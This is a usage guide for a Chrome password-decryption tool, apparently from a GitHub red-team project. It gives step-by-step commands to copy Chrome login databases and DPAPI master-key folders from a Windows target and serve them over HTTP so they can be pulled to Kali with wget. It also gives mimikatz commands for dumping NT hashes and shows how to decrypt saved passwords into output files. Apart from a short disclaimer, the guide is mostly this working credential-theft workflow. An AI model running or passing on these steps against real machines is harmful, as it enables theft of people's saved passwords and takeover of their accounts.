# chrome-login-decrypt.py — Usage Guide

Offline Chrome password decryptor for Linux / Kali Linux.  
Part of: [mohanmg04/browser-data-extractor](https://github.com/mohanmg04/browser-data-extractor)

> For authorized penetration testing and security research only.

---

## What This Script Does

Decrypts saved Chrome passwords **offline on Kali Linux** using files copied from a Windows target machine.  
No need to run anything suspicious on the target beyond copying a few files.

---

## Before You Start — Install Dependencies

```bash
pip install cryptography
```

```bash
pip install impacket
```

Or on Kali:
```bash
apt install python3-impacket
```

---

## Step 1 — Copy These Files From Windows

Run this PowerShell on the **target Windows machine**:

```powershell
$dest = "C:\Temp\chrome_dump"
```

```powershell
New-Item -ItemType Directory -Force $dest | Out-Null
```

```powershell
Copy-Item "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Login Data" $dest
```

```powershell
Copy-Item "$env:LOCALAPPDATA\Google\Chrome\User Data\Local State" $dest
```

```powershell
$sid = [System.Security.Principal.WindowsIdentity]::GetCurrent().User.Value
```

```powershell
Write-Host "Your SID: $sid"
```

```powershell
Copy-Item -Recurse "$env:APPDATA\Microsoft\Protect\$sid" "$dest\Protect\$sid"
```

Note the SID value — you will need it later.

---

## Step 2 — Transfer Files to Kali

**Option A — Python HTTP server (easiest):**

On Windows:
```bash
python -m http.server 8888 --directory C:\Temp\chrome_dump
```

On Kali:
```bash
wget -r -np http://<TARGET_IP>:8888/ -P /tmp/chrome_dump/
```

**Option B — SMB / SCP / USB** — any method works.

---

## Step 3 — Choose Your Decryption Mode

---

### Mode 1 — You Have the Windows User Password

```bash
python chrome-login-decrypt.py --LoginData "/tmp/chrome_dump/Login Data" --LocalState "/tmp/chrome_dump/Local State" --MasterKeyDir /tmp/chrome_dump/Protect/S-1-5-21-...-1001/ --SID S-1-5-21-...-1001 --Password "Winter2024!"
```

---

### Mode 2 — You Have the NT Hash (from mimikatz)

Get the hash on the Windows machine:

```
mimikatz# sekurlsa::logonpasswords
```

```
mimikatz# lsadump::sam
```

Then decrypt offline:

```bash
python chrome-login-decrypt.py --LoginData "/tmp/chrome_dump/Login Data" --LocalState "/tmp/chrome_dump/Local State" --MasterKeyDir /tmp/chrome_dump/Protect/S-1-5-21-...-1001/ --SID S-1-5-21-...-1001 --NTHash 31d6cfe0d16ae931b73c59d7e0c089c0
```

---

### Mode 3 — You Have the Raw Master Key (Best for Chrome 127+)

For Chrome 127+ which uses v20 (App-Bound Encryption), the master key cannot be derived offline.  
Run `chrome-masterkey-extractor.ps1` on the Windows machine first:

On Windows (as Administrator):
```powershell
.\chrome-masterkey-extractor.ps1 -Browser chrome
```

This saves `master_key.txt` with the hex key. Then on Kali:

```bash
python chrome-login-decrypt.py --LoginData "/tmp/chrome_dump/Login Data" --RawMasterKey 7a3f9c2e1b8d4f6a...
```

---

## Step 4 — Save the Output

Save as JSON:
```bash
python chrome-login-decrypt.py --LoginData "/tmp/chrome_dump/Login Data" --RawMasterKey <hex> --Output creds.json
```

Save as CSV:
```bash
python chrome-login-decrypt.py --LoginData "/tmp/chrome_dump/Login Data" --RawMasterKey <hex> --Output creds.csv
```

Save as TXT:
```bash
python chrome-login-decrypt.py --LoginData "/tmp/chrome_dump/Login Data" --RawMasterKey <hex> --Output creds.txt
```

---

## Collect Only (No Decryption Needed)

Just want to see what URLs and usernames are saved — without decrypting passwords:

```bash
python chrome-login-decrypt.py --LoginData "/tmp/chrome_dump/Login Data" --CollectOnly
```

---

## Show File Copy Instructions In Terminal

```bash
python chrome-login-decrypt.py --help-copy
```

---

## All Arguments

| Argument | Description |
|----------|-------------|
| `--LoginData PATH` | Path to copied `Login Data` file **(required)** |
| `--LocalState PATH` | Path to copied `Local State` file |
| `--MasterKeyDir DIR` | Path to copied `Protect\<SID>\` folder |
| `--SID S-1-5-...` | Windows user SID |
| `--Password PASS` | Windows user plaintext password |
| `--NTHash HASH` | NT hash (32 hex chars) |
| `--RawMasterKey HEX` | Raw AES key in hex (64 chars) |
| `--CollectOnly` | Show URLs + usernames only, no decryption |
| `--Output FILE` | Save to `.json` / `.csv` / `.txt` |
| `--Verbose` | Show debug output |
| `--HideBanner` | Hide the ASCII banner |
| `--help-copy` | Print file collection instructions |

---

## Which Mode Should I Use?

```
Do you have the raw master key?  (chrome-masterkey-extractor.ps1 output)
  YES  ->  Use Mode 3: --RawMasterKey
  NO
   |
   Do you have the Windows password?
     YES  ->  Use Mode 1: --Password
     NO
      |
      Do you have the NT hash?
        YES  ->  Use Mode 2: --NTHash
        NO   ->  Use --CollectOnly (see URLs/usernames only)
```

---

## Common Errors

| Error | Fix |
|-------|-----|
| `MasterKey file 'GUID' not found` | Make sure you copied the full `Protect\<SID>\` folder including all files inside |
| `MasterKey decryption failed` | Wrong password or SID — double check both |
| `v20 offline decryption not possible` | Run `chrome-masterkey-extractor.ps1` on Windows to get `--RawMasterKey` |
| `No 'encrypted_key' found` | Wrong `Local State` file path |
| `Login Data not found` | Wrong path — check spaces in filename (`Login Data`) |

---

## Disclaimer

This tool is intended exclusively for authorized penetration testing, red team operations, and security research on systems you own or have explicit written permission to test.  
The author assumes no liability for misuse.

---

## License

MIT -- see [LICENSE](LICENSE)
